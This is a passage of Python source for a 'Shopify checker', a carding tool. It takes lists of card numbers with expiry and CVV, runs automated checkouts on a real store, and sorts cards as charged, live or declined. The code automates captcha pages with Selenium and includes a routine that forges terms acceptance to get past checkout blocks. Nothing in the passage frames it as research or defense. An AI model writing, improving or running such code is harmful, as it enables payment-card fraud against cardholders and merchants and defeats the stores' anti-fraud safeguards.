                    EC.presence_of_element_located((By.CSS_SELECTOR, "input[type='checkbox']"))
                )
                checkboxes = driver.find_elements(By.CSS_SELECTOR, "input[type='checkbox']")
                clicked = 0
                for cb in checkboxes:
                    try:
                        if not cb.is_selected():
                            cb.click()
                            clicked += 1
                            time.sleep(0.5)
                    except Exception:
                        pass
                self._log(f"clicked {clicked} checkboxes")
            except Exception:
                pass

            try:
                btns = driver.find_elements(By.CSS_SELECTOR,
                    "button[type='submit'], button:contains('Accept'), button:contains('Continue')")
                for b in btns[:3]:
                    try:
                        b.click()
                        time.sleep(1)
                    except Exception:
                        pass
            except Exception:
                pass

            for _ in range(30):
                try:
                    ta = driver.find_element(By.CSS_SELECTOR, "textarea[name='h-captcha-response']")
                    if ta and ta.get_attribute('value'):
                        self._log("hCaptcha token found")
                        break
                except Exception:
                    pass
                time.sleep(1)

            try:
                for c in driver.get_cookies():
                    try:
                        self.session.cookies.set(c['name'], c['value'])
                    except Exception:
                        pass
            except Exception:
                pass

            driver.quit()
            return True
        except Exception as e:
            self._log(f"selenium error: {e}")
            return False

    def _attempt_terms_bypass(self, original_payload):
        self._log("[terms] ⚡ WAITING_PENDING_TERMS — attempting bypass...")
        import copy
        payload = copy.deepcopy(original_payload)
        try:
            if _SELENIUM_OK:
                self._solve_with_selenium(self.checkout_url)

            ref = self.session.get(self.checkout_url, headers={
                "User-Agent": self.headers.get('user-agent'),
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            })
            if ref.status_code == 200:
                rt = ref.text
                terms_token = None
                terms_patterns = [
                    ('termsToken&quot;:&quot;', '&quot;'),
                    ('acceptTermsToken&quot;:&quot;', '&quot;'),
                    ('pendingTermsToken&quot;:&quot;', '&quot;'),
                    ('termsAcceptanceToken&quot;:&quot;', '&quot;'),
                    ('"termsToken":"', '"'),
                    ('"acceptTermsToken":"', '"'),
                    ('"pendingTermsToken":"', '"'),
                    ('"termsAcceptanceToken":"', '"'),
                ]
                for start, end in terms_patterns:
                    terms_token = find_between(rt, start, end)
                    if terms_token:
                        break
                if not terms_token:
                    m2 = re.search(r'terms[^"]{0,40}token[^"]{0,40}[:=]\s*"?([a-zA-Z0-9_\-]{10,})"?', rt, re.IGNORECASE)
                    if m2:
                        terms_token = m2.group(1)

                nst = re.search(r'name="serialized-sessionToken"\s+content="&quot;([^"]+)&quot;"', rt)
                if nst:
                    payload["variables"]["input"]["sessionInput"]["sessionToken"] = nst.group(1)
                nq = find_between(rt, 'queueToken&quot;:&quot;', '&quot;')
                if nq:
                    payload["variables"]["input"]["queueToken"] = nq

                new_cp = find_between(rt, 'checkpointToken&quot;:&quot;', '&quot;')
                if not new_cp:
                    new_cp = find_between(rt, 'captchaToken&quot;:&quot;', '&quot;')
                if new_cp:
                    payload["variables"]["input"]["checkpointData"] = {"token": new_cp}

                if terms_token:
                    if not payload["variables"]["input"].get("checkpointData"):
                        payload["variables"]["input"]["checkpointData"] = {}
                    payload["variables"]["input"]["checkpointData"]["termsToken"] = terms_token
                    payload["variables"]["input"]["checkpointData"]["acceptedTerms"] = True
                    self._log(f"[terms] termsToken = {terms_token[:30]}...")
                else:
                    self._log("[terms] termsToken NOT found in HTML")
            try:
                for line in payload["variables"]["input"].get("delivery", {}).get("deliveryLines", []):
                    line["destinationChanged"] = False
            except Exception:
                pass
            payload["variables"]["attemptToken"] = f"terms-bypass-{random.random()}"
            time.sleep(1.5)
            url = f"{self.graphql_base or self.base_url}/checkouts/unstable/graphql"
            resp = self.session.post(url, headers=self._make_graphql_headers(), json=payload)
            if resp.status_code == 200:
                data = resp.json()
                completion = data.get("data", {}).get("submitForCompletion", {}) or {}
                receipt = completion.get("receipt")
                if receipt and receipt.get("id"):
                    return {"bypassed": True, "receipt": receipt}
                errors = completion.get("errors", [])
                codes = [e.get("code") for e in errors if e.get("code")]
                self._log(f"[terms] bypass failed: {codes}")
                return {"bypassed": False, "error": f"errors: {codes}"}
            return {"bypassed": False, "error": f"HTTP {resp.status_code}"}
        except Exception as e:
            return {"bypassed": False, "error": str(e)[:200]}

    def submit_for_completion(self, vault_id, address, card_number=""):
        self._log("STEP 12 — SubmitForCompletion ...")
        if not self.session_token:
            return None
        if not vault_id:
            return None
        if not self.payment_method_identifier:
            self._log("paymentMethodIdentifier missing — cannot submit")
            return {"__reject__": "NO_PAYMENT_METHOD_IDENTIFIER"}

        url = f"{self.graphql_base or self.base_url}/checkouts/unstable/graphql"
        headers = self._make_graphql_headers()
        payload = self._submit_payload(vault_id, address, destination_changed=False)

        max_retries = 12
        for attempt_num in range(max_retries):
            try:
                r = self.session.post(url, json=payload, headers=headers)
            except Exception as e:
                self._log(f"submit exception: {e}")
                return None
            self._track_response(r.text[:300])
            try:
                res = r.json()
            except Exception:
                return None
            if 'errors' in res and res.get('data') is None:
                self._log(f"GraphQL errors: {res['errors']}")
                return None

            data     = res.get('data', {})
            submit   = data.get('submitForCompletion', {})
            typename = submit.get('__typename', '')

            if typename in ('SubmitSuccess', 'SubmitAlreadyAccepted', 'SubmittedForCompletion'):
                receipt    = submit.get('receipt', {})
                return receipt.get('id')

            elif typename == 'SubmitFailed':
                return None

            elif typename == 'Throttled':
                poll_after       = submit.get('pollAfter', 1000)
                self.queue_token = submit.get('queueToken', self.queue_token)
                time.sleep(max(1.0, (poll_after or 1000) / 1000.0))
                payload['variables']['input']['queueToken'] = self.queue_token
                continue

            elif typename == 'CheckpointDenied':
                self._log(f"CheckpointDenied: {submit.get('redirectUrl')}")
                if _SELENIUM_OK:
                    self._solve_with_selenium(self.checkout_url)
                return {"__reject__": "CAPTCHA_REQUIRED"}

            elif typename == 'SubmitRejected':
                errors = submit.get('errors', [])
                codes  = [e.get('code','') for e in errors]
                self._log(f"SubmitRejected codes: {codes}")

                if any(c in codes for c in ("WAITING_PENDING_TERMS", "TAX_NEW_TAX_MUST_BE_ACCEPTED", "PENDINGTERMVIOLATION")):
                    tr = self._attempt_terms_bypass(payload)
                    if tr.get("bypassed"):
                        receipt = tr.get("receipt") or {}
                        return receipt.get('id')
                    return {"__reject__": "WAITING_PENDING_TERMS"}

                if 'PAYMENTS_PROPOSED_GATEWAY_UNAVAILABLE' in codes:
                    return {"__reject__": "PAYMENTS_PROPOSED_GATEWAY_UNAVAILABLE"}
                if any(c in SITE_SKIP_CODES for c in codes):
                    return {"__reject__": codes[0]}
                return {"__reject__": codes[0] if codes else "SUBMIT_REJECTED"}

            else:
                time.sleep(0.5)
                if attempt_num < max_retries - 1:
                    continue
                return None

        return None

    def _try_3ds_http(self, redirect_url):
        if not redirect_url:
            return False
        try:
            r = self.session.get(redirect_url, headers={
                "User-Agent": self.headers.get('user-agent'),
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "Referer": self.checkout_url,
            })
            low = (r.url or "").lower() + " " + (r.text or "").lower()[:2000]
            if any(x in low for x in ["thank", "success", "complete", "confirmed"]):
                return True
        except Exception:
            pass
        return False

    def run(self, cc_details):
        info(f"Checking: {cc_details}")
        info(f"Target  : {self.base_url}")
        print()

        if not self.get_initial_session():
            fail("Session init failed")
            return ("ERROR", "session_init_failed")

        if not self.find_cheapest_product():
            fail("No available product found")
            return ("ERROR", "no_product")

        if self.product_price:
            info(f"Product : {self.product_title[:40]}  ${self.product_price}")
        print()

        if not self.add_to_cart():
            fail("Add to cart failed")
            return ("ERROR", "cart_add_failed")

        if not self.start_checkout():
            fail("Could not start checkout")
            return ("ERROR", "checkout_start_failed")

        if not self.get_checkout_metadata():
            fail("Missing session token")
            return ("ERROR", "no_session_token")

        if not self.payment_method_identifier:
            fail("No paymentMethodIdentifier — shop doesn't expose direct card gateway")
            return ("GATEWAY_UNAVAILABLE", "NO_PAYMENT_METHOD_IDENTIFIER")

        vault_id = self.vault_card(cc_details)
        if not vault_id:
            fail("Card vaulting failed")
            return ("ERROR", "vault_failed")

        address = self.get_random_address()
        result  = self.submit_for_completion(vault_id, address, card_number=cc_details.split('|')[0])

        print()
        print(color("  ─── Last API Responses ──────────────────────────", CYAN))
        for i, line in enumerate(self._last_responses, 1):
            print(color(f"  [{i}] {line}", DIM))
        print(color("  ─────────────────────────────────────────────────", CYAN))
        print()

        if isinstance(result, dict) and '__reject__' in result:
            code = result['__reject__']
            if code == 'PAYMENTS_PROPOSED_GATEWAY_UNAVAILABLE':
                fail(f"GATEWAY_UNAVAILABLE  │  {cc_details}  │  {code}")
                return ("GATEWAY_UNAVAILABLE", code)
            if code == 'WAITING_PENDING_TERMS':
                warn(f"TERMS_REQUIRED  │  {cc_details}  │  site requires terms acceptance")
                return ("GATEWAY_UNAVAILABLE", "WAITING_PENDING_TERMS")
            if code == 'CAPTCHA_REQUIRED':
                warn(f"CAPTCHA  │  {cc_details}  │  site requires hCaptcha")
                return ("CAPTCHA", code)
            if code in CCN_LIVE_CODES:
                ok(f"CCN_LIVE  │  {cc_details}  │  {code}")
                return ("CCN_LIVE", code)
            if code in APPROVAL_CODES:
                warn(f"APPROVED  │  {cc_details}  │  {code}")
                return ("APPROVED", code)
            fail(f"DECLINED  │  {cc_details}  │  {code}")
            return ("DECLINED", code)

        if not result:
            fail(f"ERROR  │  {cc_details}  │  no receipt")
            return ("ERROR", "no_receipt")

        receipt_id = result
        info(f"Receipt received: {receipt_id} — polling...")
        status, rid, detail = self._poll_receipt(receipt_id)

        if status == "CHARGED":
            token = detail.get('token', '') if isinstance(detail, dict) else ''
            order_id = ''
            if isinstance(detail, dict):
                oi = detail.get('orderIdentity') or {}
                order_id = oi.get('id', '') if isinstance(oi, dict) else ''
            ok(f"CHARGED  │  {cc_details}  │  receipt={rid} order={order_id} token={token[:16]}")
            return ("CHARGED", f"{rid} order={order_id}")

        elif status == "DECLINED":
            if isinstance(detail, dict):
                code = detail.get('code', 'UNKNOWN')
                msg  = detail.get('msg', '')
                live = classify_ccn_live(code)
                if live:
                    ok(f"CCN_LIVE  │  {cc_details}  │  {code}")
                    return ("CCN_LIVE", f"{code} | {msg}")
                fail(f"DECLINED  │  {cc_details}  │  {code} — {msg}")
                return ("DECLINED", f"{code} | {msg}")
            fail(f"DECLINED  │  {cc_details}  │  {detail}")
            return ("DECLINED", str(detail))

        elif status == "CAPTCHA":
            code = detail.get('code', '') if isinstance(detail, dict) else ''
            warn(f"CAPTCHA  │  {cc_details}  │  {code}")
            return ("CAPTCHA", code)

        elif status == "ACTION_REQUIRED":
            action = detail.get('action') or {} if isinstance(detail, dict) else {}
            redirect_url = ""
            if isinstance(action, dict):
                redirect_url = action.get('url') or action.get('offsiteRedirect') or ""
            if redirect_url and self._try_3ds_http(redirect_url):
                ok(f"CHARGED (3DS)  │  {cc_details}")
                return ("CHARGED", f"3ds {redirect_url[:60]}")
            warn(f"3DS_REQUIRED  │  {cc_details}  │  {redirect_url[:80]}")
            return ("PENDING", f"3ds {redirect_url[:120]}")

        elif status == "PENDING":
            warn(f"PENDING  │  {cc_details}  │  {detail}")
            return ("PENDING", str(detail))

        else:
            fail(f"ERROR  │  {cc_details}  │  {detail}")
            return ("ERROR", str(detail))


def _usage():
    print("""
USAGE:
    python3 shopify_checker.py -c "4111111111111111|12|2029|123" -u https://shop.com
    python3 shopify_checker.py -f cards.txt -u https://shop.com

OPTIONS:
    -c CARD   single card (number|month|year|cvv)
    -f FILE   cards file
    -u URL    target shopify store (default: https://obliphica.com)
    -d        save debug checkout html
    -v        verbose logging
    -h        help
""")


def main():
    print(BANNER)
    argv = sys.argv[1:]
    base_url    = "https://obliphica.com"
    single_card = None
    card_file   = None
    save_debug  = False
    verbose     = False

    i = 0
    while i < len(argv):
        a = argv[i]
        if a in ('-u', '--url') and i + 1 < len(argv):
            base_url = argv[i + 1]; i += 2
        elif a in ('-c', '--card') and i + 1 < len(argv):
            single_card = argv[i + 1]; i += 2
        elif a in ('-f', '--file') and i + 1 < len(argv):
            card_file = argv[i + 1]; i += 2
        elif a in ('-d', '--debug'):
            save_debug = True; i += 1
        elif a in ('-v', '--verbose'):
            verbose = True; i += 1
        elif a in ('-h', '--help'):
            _usage(); return 0
        else:
            i += 1

    if not single_card and not card_file:
        _usage(); return 1

    if single_card:
        cards = [single_card]
    else:
        if not os.path.exists(card_file):
            fail(f"cards file not found: {card_file}")
            return 1
        cards = [l.strip() for l in open(card_file, encoding='utf-8') if l.strip() and not l.startswith('#')]
        if not cards:
            fail("no cards loaded")
            return 1

    info(f"Target : {base_url}")
    info(f"Cards  : {len(cards)}")
    print()

    counts = {}
    for idx, cc in enumerate(cards, 1):
        print(color(f"── [{idx}/{len(cards)}] ──────────────────────────────", CYAN))
        checker = ShopifyChecker(base_url=base_url, save_debug=save_debug)
        checker._verbose = verbose
        try:
            cat, detail = checker.run(cc)
        except KeyboardInterrupt:
            warn("interrupted by user")
            break
        except Exception as e:
            fail(f"EXCEPTION: {e}")
            cat, detail = "ERROR", str(e)[:120]
        counts[cat] = counts.get(cat, 0) + 1
        try:
            save_result(cat, f"{cc} | {detail}")
        except Exception:
            pass
        print()
        time.sleep(random.uniform(0.8, 2.0))

    print(color("═" * 60, CYAN))
    print(color("  SUMMARY", BOLD + CYAN))
    for k, v in sorted(counts.items(), key=lambda x: -x[1]):
        print(f"  {k:<22} {v}")
    print(color("═" * 60, CYAN))
    return 0


if __name__ == "__main__":
    sys.exit(main())
